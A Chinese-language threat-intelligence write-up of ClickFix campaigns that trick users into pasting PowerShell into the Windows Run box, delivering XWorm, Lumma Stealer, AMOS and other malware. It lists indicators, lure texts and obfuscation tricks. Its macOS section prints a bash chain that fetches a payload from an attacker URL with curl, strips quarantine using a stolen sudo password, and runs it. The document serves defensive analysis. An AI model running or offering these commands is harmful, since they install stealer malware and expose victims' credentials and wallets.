# [事件] XWorm木马借网页假验证错误弹窗ClickFix粘贴执行PowerShell落地

* **攻击类型**：ClickFix 剪贴板命令诱导（伪造浏览器崩溃/Word 报错/Cloudflare Turnstile/reCAPTCHA 人机验证/社交平台验证弹窗 + `Win + R` 运行框人工粘贴执行 PowerShell/LOLBin）投递 XWorm 等远控木马及窃密家族
* **活跃时间与地区**：2024 年 3 月至 2025 年 8 月持续大规模活跃（Storm-1607 最早于 2024 年 3–6 月使用；2025 年 3–6 月多个高活跃波次覆盖欧美及全球）；覆盖全球范围（含美国、加拿大、德国、葡萄牙、瑞士、卢森堡、法国、匈牙利、墨西哥等）；Microsoft Threat Intelligence 与 Microsoft Defender Experts 监测显示每日波及全球**数千台**企业与个人终端（2025 年初即便在启用 EDR 的环境中每月仍观测到数千台设备执行 ClickFix 命令）；单个恶意广告分流渠道单日即可向欺诈与 ClickFix 落地页引流数万至数十万独立访客；针对美加的 Storm-1607 单波钓鱼邮件达数万封，针对德国的 Storm-0426 单波钓鱼邮件达数千封
* **涉事软件与样本**：
  * **伪装品牌与界面模板**：Google Chrome `"Aw, Snap!"` 崩溃报错页、Microsoft Word Online 扩展缺失报错弹窗、Cloudflare Turnstile 人机验证、Google reCAPTCHA、Discord 服务器入群验证、Google Meet、美国社会保障局（SSA）、德国托管商（IONOS 仿冒）、葡萄牙税务局、美国电信商 Spectrum、ClickFix 地下生成器套件（月租 US$200–US$1,500 或单次买断 US$200–US$500，内置上述模板及英/德/西/法/意/葡 6 种语言）
  * **投递载荷家族**：远控木马（RATs：XWorm、AsyncRAT、NetSupport、SectopRAT、ScreenConnect）、信息窃密器（Lumma Stealer、Lampion、Atomic macOS Stealer / AMOS 及其 Poseidon/Odyssey 变体）、加载器（DarkGate、Latrodectus、MintsLoader）、Rootkit（基于开源 r77 修改的 OBSCURE#BAT）；常用内存注入目标 LOLBin 包括 `msbuild.exe`、`regasm.exe`、`powershell.exe`、`mshta.exe`、`rundll32.exe`
  * **关联钓鱼/载荷域名与 URL**：
    * ClickFix 落地页：`mein-lonos-cloude[.]de`（MintsLoader）、`access-ssa-gov[.]es`（仿冒 SSA）、`binancepizza[.]info`（仿冒 Cloudflare Turnstile）、`panel-spectrum[.]net`（仿冒 Spectrum，针对 macOS）、`guildmerger[.]co/verify/eminem`（仿冒 Discord，`OBSCURE#BAT`）
    * 载荷托管 URL / 域名：`tesra[.]shop`（Lumma Stealer 恶意广告）、`cqsf[.]live`（Latrodectus 入侵站挂马）、`derko-meru[.]online`（MintsLoader C2）、`access-ssa-gov[.]es/ClientSetup.exe`（ScreenConnect）、`files.catbox[.]moe/snenal.bat`（`OBSCURE#BAT`）、`applemacios[.]com/vv/install.sh` 与 `applemacios[.]com/vv/update` 与 `applemacios[.]com/getrur/update`（macOS AMOS）、`objectstorage.ap-singapore-2.oraclecloud.com`
    * C2 IP 地址：`185.234.72[.]186`、`45.94.31[.]176`（`OBSCURE#BAT`）；`3.138.123[.]13`、`16.171.23[.]221`、`3.23.103[.]13`、`83.242.96[.]159`、`5.8.9[.]77`（Lampion）
  * **微软披露关联样本 SHA-256 哈希**：
    * `061d378ffed42913d537da177de5321c67178e27e26fca9337e472384d2798c8`
    * `592ef7705b9b91e37653f9d376b5492b08b2e033888ed54a0fd08ab043114718`
    * `8fb329ae6b590c545c242f0bef98191965f7afed42352a0c84ca3ccc63f68629`
    * `d9ffe7d433d715a2bf9a31168656e965b893535ab2e2d9cab81d99f0ce0d10c9`
    * `f77c924244765351609777434e0e51603e7b84c5a13eef7d5ec730823fc5ebab`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（钓鱼、恶意广告与入侵挂马三条入口）

* **行为序列与强迫交互**：
  1. **钓鱼邮件（附件或重定向链接）**：早期（2024 年 3–6 月）Storm-1607 向美加企业发送数万封发票/付款主题邮件，附带如 `reports_528647.html` 的本地 HTML 附件；2025 年起攻击者普遍改为在邮件中嵌入 URL 或借助 Google Ads URL 重定向掩盖真实跳板（如 2025 年 3 月 Storm-0426 仿冒托管商发送数千封德语账单邮件，经被入侵站点上的 Prometheus TDS 重定向至 `mein-lonos-cloude[.]de`；2025 年 6 月借被入侵巴西域名发送仿冒美国社保局邮件，点击 `"Download Statement"` 后经 Google Ads 跳转至西班牙域名 `access-ssa-gov[.]es`；2025 年 5 月 Lampion 活动发送含 ZIP/HTML 的邮件跳转至假冒葡萄牙税务局网站）。
  2. **恶意广告（Malvertising）**：2025 年 4 月微软监测到免费/盗版影视流媒体网站被植入恶意广告重定向，受害者点击影片「Play」按钮后，新标签页即弹出 ClickFix 落地页并投递 Lumma Stealer（该渠道单日可向欺诈落地页输送数万至数十万访客）。
  3. **水坑入侵挂马（Drive-by Compromise）**：自 2025 年 3 月初起，Storm-0249 利用 WordPress 等漏洞入侵合法网站；受害者打开正常网页后短暂显示原内容，随即被前端脚本整体替换为仿冒 Cloudflare Turnstile 的 ClickFix 验证覆盖层。
* **真实诱骗原话 / 界面文案**：

> **【钓鱼邮件按钮与报错页面标签】**
> * `"Download Statement"`（下载对账单 —— 仿冒美国社保局邮件中的行动号召按钮）
> * `"Aw, Snap!"`（“哎呀，崩溃了！” —— 早期 Chrome 崩溃错误模板）
> * `"How to fix"`（如何修复 —— 仿冒 Microsoft Word 新建文档报错弹窗上的引导按钮）

#### 阶段 2：网页假验证/错误弹窗触发与静默剪贴板写入

* **行为序列与强迫交互**：
  1. 在 `binancepizza[.]info` 等仿冒 Cloudflare Turnstile 落地页中，页面加载 Font Awesome CSS 样式还原验证框外观，并嵌入隐藏 `iframe`（`field.html`），其中 `contentEl` 呈现 `"Verify you are human"` 复选框。
  2. 当受害者勾选验证框或点击仿冒 Discord 站点（`guildmerger[.]co/verify/eminem`）的 `"Verify"` 按钮（或点击仿冒 Word 报错页的 `"How to fix"`、仿冒 Spectrum 页面的 `"Alternate verification"`）后，页面通过 `runVerification()` 播放假加载动画，并通过 `postMessage("trigger")` 通知主窗口（或由主窗口 `verifyBtn` 监听事件直接触发）。
  3. 脚本调用浏览器剪贴板 API `navigator.clipboard.writeText(codeToCopy)`（旧版页面使用已弃用的 `document.execCommand()`），在不向用户展示真实命令的前提下，将恶意 PowerShell / `mshta` / `cmd` 命令行静默写入操作系统剪贴板。
* **真实诱骗原话 / 界面文案**：

> **【假验证弹窗与按钮文案】**
> * `"Verify you are human"`（验证您是人类 —— 仿冒 Cloudflare Turnstile 复选框文案）
> * `"Verify"`（验证 —— 仿冒 Discord 入群验证按钮）
> * `"Alternate verification"`（备选验证方式 —— 仿冒 Spectrum 的 ClickFix 页面按钮）

#### 阶段 3：端内强迫交互（诱导打开 `Win + R` 运行框粘贴回车）

* **行为序列与强迫交互**：
  1. 写入剪贴板的同时，网页弹窗立即切换为分步操作指引，诱导用户按下 `Win + R` 调出 Windows「运行（Run）」对话框，依次执行粘贴（`Ctrl + V`）并按 `Enter` 确认。
  2. 微软分析指出，早期 ClickFix 页面曾要求用户直接打开 Windows Terminal 或 PowerShell 窗口粘贴，但因 Windows Terminal 对多行文本粘贴会弹出安全警告弹窗从而劝退部分受害者，攻击者遂全面转向仅接受单行输入（受 `MAX_PATH` 259 字符上限限制）且不触发多行警告的 Windows `Run` 对话框（由 `explorer.exe` 加载 `tiptsf.dll` 处理，调用 `ShellExecute` / `CreateProcess` 并记录于 `RunMRU` 注册表键）。
  3. 为进一步欺骗仅瞥见输入框尾部文字的受害者，攻击者在剪贴板命令末尾追加 `#` 注释形式的“假验证 ID”或伪装提示语，使运行框右侧截断显示看似正常的核验编号；同时在部分恶意广告变体中将 HTA 脚本重命名为 `.mp3`、`.mp4`、`.ogg`、`.png` 等媒体扩展名或双扩展名（如 `file.hta.mp4`），并使用短链接服务掩盖真实载荷来源。
* **真实诱骗原话 / 界面文案**：

> **【拼接在剪贴板命令尾部用于遮蔽恶意指令的伪装注释】**
> * `✅ "I am not a robot – reCAPTCHA Verification ID: XXXX"`（我不是机器人 – reCAPTCHA 验证 ID：XXXX）
> * `# I am not a robot: CAPTCHA Verification UID: XXXX`（我不是机器人：CAPTCHA 验证 UID：XXXX）
> * `# "Human, not a robot: CAPTCHA: Verification ID: XXXX"`（人类，非机器人：CAPTCHA 验证 ID：XXXX）
> * `✔️ "Cloud identificator:XXXX"`（云端标识符：XXXX）
> * `"Microsoft Defender Services Secure Access"`（嵌套 PowerShell 命令中的伪装安全提示短语）

#### 阶段 4：PowerShell/LOLBin 无文件拉取与 XWorm 等载荷落地收割

* **行为序列与强迫交互**：
  1. 受害者按下回车后，`explorer.exe` 启动 PowerShell（广泛调用 `iwr`/`Invoke-WebRequest`、`irm`/`Invoke-RestMethod`、`iex`/`Invoke-Expression`）、`mshta.exe`、`rundll32.exe`、`wscript.exe`、`curl` 或 `bitsadmin` 等 LOLBin，通过嵌套 PowerShell、`&` 拼接、`^` 转义、`-EncodedCommand` Base64 编码或字符数组索引（`$1`）规避终端静态检测，从远程服务器拉取下一阶段载荷。
  2. 根据不同活动投递不同最终载荷：
     * **XWorm / AsyncRAT / NetSupport / SectopRAT 等 RAT 载荷**：通常不向磁盘写入 `.exe` 或 `.dll` 可执行文件，而是作为 `.NET` 程序集或 CLR 模块直接在内存中加载，并注入至 `msbuild.exe`、`regasm.exe` 或 `powershell.exe` 等合法系统进程中运行，使攻击者获得持久化远程交互控制、环境探测、横向移动与凭证窃取能力。
     * **Lampion 多阶段银行窃密链**：PowerShell 下载混淆 `.vbs` → 写入第二个 `.vbs` 至 `%TEMP%` 并创建隐藏计划任务 → 下载第三个更大体积 `.vbs` 侦察并检测杀软/沙箱后回传 C2 → 在启动目录生成以主机名命名的 `.cmd` 并计划重启 → 重启后通过 `rundll32.exe` 加载大体积 DLL。
     * **macOS 跨平台衍生分支（AMOS）**：在针对 Spectrum 用户的跨平台活动中，针对 macOS 设备在后台静默写入 Shell 命令，循环弹出 `"System Password:"` 提示框并调用 `dscl . -authonly` 校验真实登录密码存入 `/tmp/.pass`，随后从 `hxxps[:]//applemacios[.]com/getrur/update`（或 `/vv/update`）下载 AMOS，借助窃取的密码执行 `sudo -S xattr -c` 清除隔离属性并 `chmod +x` 运行窃取浏览器 Cookie、密码及加密货币钱包。
* **真实诱骗原话 / 界面文案**：

> **【macOS 分支伪造系统密码验证提示（出自同一微软报告）】**
> * `"System Password:"`（系统密码： —— 终端循环弹窗逼迫用户输入 macOS 管理员密码）

---

### 真实样本静态逆向与代码对抗特征

* **网页 `iframe` 触发与剪贴板静默写入机制（`binancepizza[.]info` / 仿冒 Discord 页面）**：
  * 仿冒 Cloudflare Turnstile 页面引用 Font Awesome CSS 渲染验证控件，并在隐藏 `iframe`（`field.html`）内通过 `contentEl` 绑定点击事件：用户点击复选框后触发 `runVerification()` 播放假校验动画并向父窗口发送 `postMessage("trigger")`，父窗口监听消息后立即调用 `navigator.clipboard.writeText(codeToCopy)` 覆写剪贴板。
  * 仿冒 Discord 页面（`OBSCURE#BAT` 活动）省略隐藏 `iframe`，直接在主窗口为 `verifyBtn` 绑定 `addEventListener`，点击后调用 `navigator.clipboard.writeText(command)` 写入命令。
* **`Run` 对话框机制与 `RunMRU` 混淆对抗特征**：
  * Windows `Win + R` 运行框由 `explorer.exe` 加载 `tiptsf.dll` 提供输入处理，通过 `ShellExecute`/`CreateProcess` 启动命令，输入长度受 `MAX_PATH`（含空字符 `\0` 在内实际可用上限 259 字符）限制；执行成功后命令历史自动写入注册表 `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU`。
  * 微软披露的攻击者命令行混淆手法包括：多重嵌套 `cmd.exe` 叠加、插入脱字符 `^` 打断关键字、利用 `&` 符号拼接字符串片段、通过 `$1` 索引截取字符重组命令，以及利用 Cyrillic/Greek 等非拉丁 Unicode 字符集混淆参数。
* **macOS 分支密码窃取与去隔离命令链**：
  ```bash
  username=$(whoami)
  # 循环弹窗索要 "System Password:" 并用 dscl . -authonly 校验正确性，写入 /tmp/.pass
  curl -o /tmp/update https://applemacios.com/getrur/update
  sudo -S xattr -c /tmp/update
  chmod +x /tmp/update
  /tmp/update
  ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Microsoft Security Blog: ClickFix Delivering XWorm & RATs](https://www.microsoft.com/en-us/security/blog/2025/08/21/think-before-you-clickfix-analyzing-the-clickfix-social-engineering-technique)
